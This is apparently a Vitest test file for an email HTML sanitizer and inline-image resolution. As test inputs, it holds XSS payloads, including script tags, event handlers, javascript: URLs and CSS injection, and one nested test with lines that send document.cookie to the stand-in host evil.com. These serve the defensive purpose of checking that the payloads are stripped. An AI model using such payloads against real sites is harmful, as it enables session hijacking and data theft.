import { describe, expect, it } from "vitest";
import {
  bodyNeedsRead,
  inlineImageIds,
  needsInlineImages,
  resolveInlineImages,
  sanitizeEmailHtml,
  storedBodyHtml,
} from "@/lib/email/sanitize-html";

describe("sanitizeEmailHtml", () => {
  it("returns null for empty input", () => {
    expect(sanitizeEmailHtml(null)).toBeNull();
    expect(sanitizeEmailHtml(undefined)).toBeNull();
    expect(sanitizeEmailHtml("")).toBeNull();
  });

  it("passes through safe plain text", () => {
    const result = sanitizeEmailHtml("Hello world");
    expect(result).toContain("Hello world");
    expect(result).toContain('class="email-content"');
  });

  it("passes through safe HTML formatting", () => {
    const input = "<p>Hello <strong>world</strong></p>";
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("<p>");
    expect(result).toContain("<strong>world</strong>");
  });

  it("strips <script> tags", () => {
    const input = '<p>Hello</p><script>alert("XSS")</script><p>World</p>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("<script>");
    expect(result).not.toContain("alert");
    expect(result).not.toContain("XSS");
  });

  it("strips event handler attributes", () => {
    const tests = [
      '<img src="x" onerror="alert(1)">',
      '<div onload="alert(1)">content</div>',
      '<a href="#" onclick="alert(1)">click</a>',
      '<body onresize="alert(1)">',
      '<img src="valid.png" onmouseover="steal()">',
    ];

    for (const input of tests) {
      const result = sanitizeEmailHtml(input);
      // Result may be null if all content is stripped
      if (result) {
        expect(result).not.toMatch(/on\w+\s*=/i);
      }
    }
  });

  it("blocks javascript: URLs in href", () => {
    const input = '<a href="javascript:alert(1)">click me</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("javascript:");
    expect(result).not.toContain("alert");
  });

  it("blocks javascript: URLs in src", () => {
    const input = '<img src="javascript:alert(1)">';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("javascript:");
  });

  it("blocks data: URLs", () => {
    const input = '<a href="data:text/html,<script>alert(1)</script>">click</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("data:text/html");
  });

  it("allows safe href URLs", () => {
    const input = '<a href="https://example.com">link</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain('href="https://example.com"');
  });

  it("allows mailto: URLs", () => {
    const input = '<a href="mailto:test@example.com">email</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("mailto:test@example.com");
  });

  it("sets target=_blank and rel=noopener on links", () => {
    const input = '<a href="https://example.com">link</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain('target="_blank"');
    expect(result).toContain("noopener");
    expect(result).toContain("noreferrer");
  });

  it("strips <style> tags", () => {
    const input = "<style>body{background:red}</style><p>content</p>";
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("<style>");
  });

  it("strips dangerous CSS properties from inline styles", () => {
    const tests = [
      '<div style="background: expression(alert(1))">content</div>',
      '<div style="behavior: url(malicious.htc)">content</div>',
      '<div style="-moz-binding: url(malicious.xml)">content</div>',
      '<div style="background: url(javascript:alert(1))">content</div>',
    ];

    for (const input of tests) {
      const result = sanitizeEmailHtml(input);
      expect(result).not.toMatch(/expression\s*\(/i);
      expect(result).not.toMatch(/url\s*\(/i);
      expect(result).not.toMatch(/behavior\s*:/i);
      expect(result).not.toMatch(/-moz-binding\s*:/i);
    }
  });

  it("allows safe inline styles", () => {
    const input = '<span style="color: red; font-size: 14px; font-weight: bold">text</span>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("color");
    expect(result).toContain("font-size");
    // color value is preserved (CSS override happens at render time via globals.css)
    expect(result).toContain("red");
  });

  it("strips <iframe> tags", () => {
    const input = '<iframe src="https://evil.com"></iframe><p>content</p>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("<iframe>");
  });

  it("strips <object> and <embed> tags", () => {
    const input = '<object data="malicious.swf"></object><embed src="malicious.swf">';
    const result = sanitizeEmailHtml(input);
    // All content stripped → null, or content without forbidden tags
    if (result) {
      expect(result).not.toContain("<object>");
      expect(result).not.toContain("<embed>");
    }
  });

  it("strips <link> tags that could load external CSS/JS", () => {
    const input = '<link rel="stylesheet" href="https://evil.com/steal.css"><p>content</p>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("<link>");
  });

  it("allows safe email table structures", () => {
    const input = "<table><tr><td><p>Cell content</p></td></tr></table>";
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("<table>");
    expect(result).toContain("<tr>");
    expect(result).toContain("<td>");
  });

  it("allows safe images with alt text", () => {
    const input = '<img src="https://example.com/logo.png" alt="Logo" width="100">';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("<img");
    expect(result).toContain("logo.png");
    expect(result).toContain('alt="Logo"');
  });

  it("strips vbscript: URLs", () => {
    const input = '<a href="vbscript:MsgBox(1)">click</a>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("vbscript:");
  });

  it("handles complex nested XSS attempts", () => {
    const input = `
      <div>
        <script>document.location='https://evil.com/?c='+document.cookie</script>
        <img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">
        <a href="javascript:void(0)" onclick="alert('XSS')">Click</a>
        <style>@import 'https://evil.com/evil.css';</style>
      </div>
    `;
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("script");
    expect(result).not.toContain("onerror");
    expect(result).not.toContain("onclick");
    expect(result).not.toContain("javascript:");
    expect(result).not.toContain("document.cookie");
    expect(result).not.toContain("evil.com");
  });

  it("handles SVG-based XSS", () => {
    const input = '<svg onload="alert(1)"><script>alert(2)</script></svg>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("onload");
    expect(result).not.toContain("alert");
  });

  it("preserves email list structures", () => {
    const input = "<ul><li>Item 1</li><li>Item 2</li></ul>";
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("<ul>");
    expect(result).toContain("<li>Item 1</li>");
  });

  it("preserves blockquotes", () => {
    const input = "<blockquote><p>Quoted text</p></blockquote>";
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("<blockquote>");
    expect(result).toContain("Quoted text");
  });

  it("wraps output in .email-content div for theme-aware CSS", () => {
    const input = "<p>Hello</p>";
    const result = sanitizeEmailHtml(input);
    expect(result).toMatch(/^<div class="email-content">/);
    expect(result).toMatch(/<\/div>$/);
  });

  it("preserves inline styles (CSS override happens at render time)", () => {
    // The sanitizer keeps inline styles; globals.css .email-content rules
    // override them with !important at render time for readability.
    const input = '<span style="color: #000000; background-color: #ffffff">text</span>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("color");
    expect(result).toContain("background-color");
  });

  it("handles emails with hardcoded dark-on-dark or light-on-light colors", () => {
    // These emails have colors that clash with the app theme.
    // The sanitizer preserves them; globals.css overrides at render time.
    const input = '<div style="color: #000; background: #000"><p>Invisible text</p></div>';
    const result = sanitizeEmailHtml(input);
    expect(result).toContain("email-content");
    // Inline styles are preserved  CSS in globals.css handles readability
    expect(result).toContain("color");
  });

  it("strips bgcolor HTML attributes", () => {
    // bgcolor is an HTML attribute that CSS !important cannot override.
    // It must be stripped at sanitization time.
    const input =
      '<table bgcolor="#FFFFFF"><tr><td bgcolor="#000000"><p>text</p></td></tr></table>';
    const result = sanitizeEmailHtml(input);
    expect(result).not.toContain("bgcolor");
  });
});

describe("inline images", () => {
  const hero = {
    filename: "hero.png",
    contentType: "image/png",
    size: 3,
    contentId: "hero-image@example.com",
    path: "mail-attachments/msg-1/hero.png",
  };

  it("names every image a body asks for, once", () => {
    const html =
      '<img src="cid:hero-image@example.com"><img src="cid:<hero-image@example.com>"><img src="cid:other%40example.com">';

    expect(inlineImageIds(html)).toEqual(["hero-image@example.com", "other@example.com"]);
  });

  it("points an inline image at the file the message wrote", () => {
    const html = '<div class="email-content"><img src="cid:hero-image@example.com" alt=""></div>';
    const resolved = resolveInlineImages(html, [hero]);

    expect(resolved).toContain(
      'src="/api/files/raw?target=user&amp;path=mail-attachments%2Fmsg-1%2Fhero.png"',
    );
    expect(resolved).not.toContain("cid:");
  });

  it("leaves an image alone while its bytes are nowhere", () => {
    const html = '<img src="cid:hero-image@example.com">';

    expect(resolveInlineImages(html, [{ ...hero, path: null }])).toContain("cid:");
    expect(resolveInlineImages(html, [])).toContain("cid:");
  });

  it("points a painted cell background at the file too", () => {
    const html = '<table><tr><td background="cid:hero-image@example.com">Text</td></tr></table>';
    const resolved = resolveInlineImages(html, [hero]);

    expect(resolved).toContain('background="/api/files/raw');
    expect(resolved).not.toContain("cid:");
  });

  it("keeps a background a browser can fetch and drops any other", () => {
    const kept = sanitizeEmailHtml(
      '<table><tr><td background="https://example.com/bg.png">Text</td></tr></table>',
    );
    expect(kept).toContain("background");

    const dropped = sanitizeEmailHtml(
      '<table><tr><td background="javascript:alert(1)">Text</td></tr></table>',
    );
    expect(dropped).not.toContain("javascript");
  });

  it("asks for a read when the body names an image the row never stored", () => {
    const html = '<img src="cid:hero-image@example.com">';

    expect(needsInlineImages(html, [])).toBe(true);
    expect(needsInlineImages(html, [{ ...hero, path: null }])).toBe(false);
    expect(needsInlineImages(html, [hero])).toBe(false);
    expect(needsInlineImages("<p>no images here</p>", [])).toBe(false);
  });
});

describe("storedBodyHtml", () => {
  const hero = {
    filename: "hero.png",
    contentType: "image/png",
    size: 3,
    contentId: "hero-image@example.com",
    path: "mail-attachments/msg-1/hero.png",
  };

  it("marks a body this build prepared", () => {
    const stored = storedBodyHtml("<p>Anbei</p>");

    expect(stored).toContain("email-content");
    expect(bodyNeedsRead(stored, [])).toBe(false);
  });

  it("asks for a body an older build kept, whatever it holds", () => {
    const older = '<div class="email-content"><p>Anbei</p></div>';

    expect(bodyNeedsRead(older, [])).toBe(true);
    expect(bodyNeedsRead(older, [hero])).toBe(true);
  });

  it("asks again for a body whose inline images never arrived", () => {
    const stored = storedBodyHtml('<img src="cid:hero-image@example.com">');

    expect(bodyNeedsRead(stored, [])).toBe(true);
    expect(bodyNeedsRead(stored, [hero])).toBe(false);
  });

  it("keeps the mark out of what the reader gets", () => {
    const stored = storedBodyHtml("<p>Anbei</p>") as string;

    expect(resolveInlineImages(stored, [])).not.toContain("<!--body:");
    expect(resolveInlineImages(stored, [])).toContain("<p>Anbei</p>");
  });
});
